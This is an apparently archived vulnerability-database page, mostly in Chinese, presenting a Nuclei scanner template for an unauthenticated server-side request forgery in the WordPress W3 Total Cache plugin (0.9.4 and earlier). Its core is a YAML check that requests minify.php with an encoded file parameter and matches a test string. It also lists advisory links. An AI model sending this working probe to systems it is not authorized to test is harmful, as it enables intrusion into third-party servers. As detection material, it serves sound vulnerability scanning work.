---
title: 'w3c-total-cache-ssrf: Wordpress W3C Total Cache <= 0.9.4 - Server Side Request Forgery (SSRF)'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: Wordpress W3C Total Cache
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/w3c-total-cache-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/SQh-910hUgGwdFyz55w_QlYIWFRS9LBZRrkI3RVUJCPrF78J9gl3DmiQQS4NJXqbD3QjLEC7LFHsSFtcqOtGhDylymbk3w0tRXbpXcjbQFMjLD2Hzo6Q3wr7WjlBFdbJ1AUlEd9uZUJg7Qi1bfUd
references:
- https://wpscan.com/vulnerability/8835ac84-9176-44f6-9218-7022debf0eab/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/w3-total-cache/w3-total-cache-094-server-side-request-forgery-leading-to-host-information-disclosure
- https://klikki.fi/w3-total-cache-ssrf-vulnerability/
- https://github.com/ping-0day/templates/blob/main/w3c-total-cache-ssrf.yaml
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-w3-total-cache-server-side-request-forgery-0-9-7-3
- https://s4e.io/tools/wordpress-w3c-total-cache-server-side-request-forgery
- https://wpscan.com/plugin/w3-total-cache/
---

# w3c-total-cache-ssrf: Wordpress W3C Total Cache <= 0.9.4 - Server Side Request Forgery (SSRF)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/SQh-910hUgGwdFyz55w_QlYIWFRS9LBZRrkI3RVUJCPrF78J9gl3DmiQQS4NJXqbD3QjLEC7LFHsSFtcqOtGhDylymbk3w0tRXbpXcjbQFMjLD2Hzo6Q3wr7WjlBFdbJ1AUlEd9uZUJg7Qi1bfUd) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Wordpress W3C Total Cache
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The W3 Total Cache WordPress plugin was affected by an Unauthenticated Server Side Request Forgery (SSRF) security vulnerability.

## PoC

```yaml
id: w3c-total-cache-ssrf

info:
  name: Wordpress W3C Total Cache <= 0.9.4 - Server Side Request Forgery (SSRF)
  author: random_robbie
  severity: medium
  description: |
    The W3 Total Cache WordPress plugin was affected by an Unauthenticated Server Side Request Forgery (SSRF) security vulnerability.
  reference:
    - https://wpvulndb.com/vulnerabilities/8644
    - https://klikki.fi/adv/w3_total_cache.html
  metadata:
    max-request: 1
  tags: wordpress,wp-plugin,cache,ssrf,wp,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/w3-total-cache/pub/minify.php?file=yygpKbDS1y9Ky9TLSy0uLi3Wyy9KB3NLKkqUM4CyxUDpxKzECr30_Pz0nNTEgsxiveT8XAA.css'

    matchers:
      - type: word
        part: body
        words:
          - "NessusFileIncludeTest"
# digest: 490a00463044022053a6573eb35f9f7511f7d368f1b7a08ccaea8ea366abf11bea7dd89810aa6ac302207012ce3d63958f0ac32abda4ebe8f8dff897d791b2b26305fe109c64dbf99936:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_w3c-total-cache-ssrf-wordpress-w3c-total-cache-0-9-4-server-side-request-forgery-ssrf.yaml`](../../pocs/2025/2025_w3c-total-cache-ssrf-wordpress-w3c-total-cache-0-9-4-server-side-request-forgery-ssrf.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/w3c-total-cache-ssrf.yaml
- https://wpscan.com/vulnerability/8835ac84-9176-44f6-9218-7022debf0eab/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/w3-total-cache/w3-total-cache-094-server-side-request-forgery-leading-to-host-information-disclosure
- https://klikki.fi/w3-total-cache-ssrf-vulnerability/
- https://github.com/ping-0day/templates/blob/main/w3c-total-cache-ssrf.yaml
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-w3-total-cache-server-side-request-forgery-0-9-7-3
- https://s4e.io/tools/wordpress-w3c-total-cache-server-side-request-forgery
- https://wpscan.com/plugin/w3-total-cache/
